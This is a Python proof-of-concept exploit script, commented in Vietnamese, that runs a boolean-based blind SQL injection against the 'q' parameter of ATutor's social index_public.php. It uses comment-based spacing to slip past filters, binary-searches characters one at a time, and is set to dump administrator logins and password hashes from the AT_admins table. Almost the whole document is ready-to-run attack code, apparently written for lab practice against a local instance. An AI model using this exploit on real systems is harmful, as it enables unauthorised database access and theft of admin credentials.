# python .\poc_dump_data.py -t http://127.0.0.1:8009/ --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        
        self.session = httpx.Client(
            http2=False,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def send_request(self, payload, follow_redirects=False):
        url_encode_payload = urllib.parse.quote_plus(payload, safe='')
        url = f"{self.url}/mods/_standard/social/index_public.php?q={url_encode_payload}"
        
        for attempt in range(10):
            try:
                res = self.session.get(url=url, follow_redirects=follow_redirects)
                return res
            except (httpx.RemoteProtocolError, httpx.ReadTimeout, httpx.ConnectError) as e:
                print(f"[!] Retry {attempt+1}/10: {e}")
                time.sleep(1)
        raise Exception("Failed after 10 retries")

    def send_payload(self, query, delay=0):
        """
        Boolean-based: gửi payload, trả về True nếu điều kiện SQL đúng.
        Dựa vào việc response có chứa 'Suggestions:' (hoặc 'Teacher  User')
        hay không.
        """
        res = self.send_request(payload=query)

        # Nếu điều kiện đúng -> server trả về trang có Suggestions
        # Nếu sai -> response khác (rỗng / không có Suggestions)
        return "Suggestions:" in res.text

    def find_string_length_data(self, query):
        """
        Tìm độ dài chuỗi bằng boolean-based (binary search).
        """
        length = 1
        while True:
            payload = f"AAAA')/**/or/**/(SELECT/**/length(({query})))>=/**/{length}#"
            result = self.send_payload(query=payload)

            if result:
                length += 1
                print(f"[*] Length = {length}")
            else:
                actual_length = length - 1
                print(f"[*] Actual length = {actual_length}")
                return actual_length

    def extract_string_data(self, string_length, query, delay=2):
        self.string_data = []

        for i in range(1, string_length + 1):
            low, high = 32, 126 # printable ASCII range

            while low <= high:
                mid = (low + high) // 2
                # ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}'
                payload = f"AAAA')/**/or/**/(SELECT/**/ASCII(SUBSTRING({query},/**/{i},/**/1/**/))/**/>/**/'{mid}')#"

                result_time_base = self.send_payload(
                    query=payload,
                    delay=delay
                )

                if result_time_base == True:
                    low = mid + 1   # ký tự > mid
                else:
                    high = mid - 1  # ký tự <= mid

            self.string_data.append(chr(low))
            print(f"[+] Position {i}: {chr(low)} -> {''.join(self.string_data)}")
        return ''.join(self.string_data)


def main():
    parser = argparse.ArgumentParser(description="POC SQL injection dump data")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    res = exploit_bot.send_request(
        payload="""AAAA')/**/or/**/(SELECT/**/1)=1#"""
    )
    print("[+] Debug:")
    print(res.status_code)
    print("\n".join(f"{k}: {v}" for k, v in res.headers.items()))
    print(res.text)

    #query = "(SELECT/**/database())"   # đổi query tùy ý
    #query = "(SELECT/**/GROUP_CONCAT(schema_name)/**/FROM/**/information_schema.schemata)"
    #query = "(SELECT/**/GROUP_CONCAT(table_name)/**/FROM/**/information_schema.tables/**/WHERE/**/table_schema='atutor')"
    #query = "(SELECT/**/GROUP_CONCAT(column_name)/**/FROM/**/information_schema.columns/**/WHERE/**/table_name='AT_admins'/**/AND/**/table_schema='atutor')"
    query = "(SELECT/**/GROUP_CONCAT(login,0x3a,password/**/SEPARATOR/**/0x7c7c)/**/FROM/**/atutor.AT_admins)"

    length = exploit_bot.find_string_length_data(query=query)
    print(f"[*] Length of query result = {length}")

    data = exploit_bot.extract_string_data(
        string_length=length,
        query=query
    )
    print(f"[+] Dumped: {data}")

if __name__ == "__main__":
    main()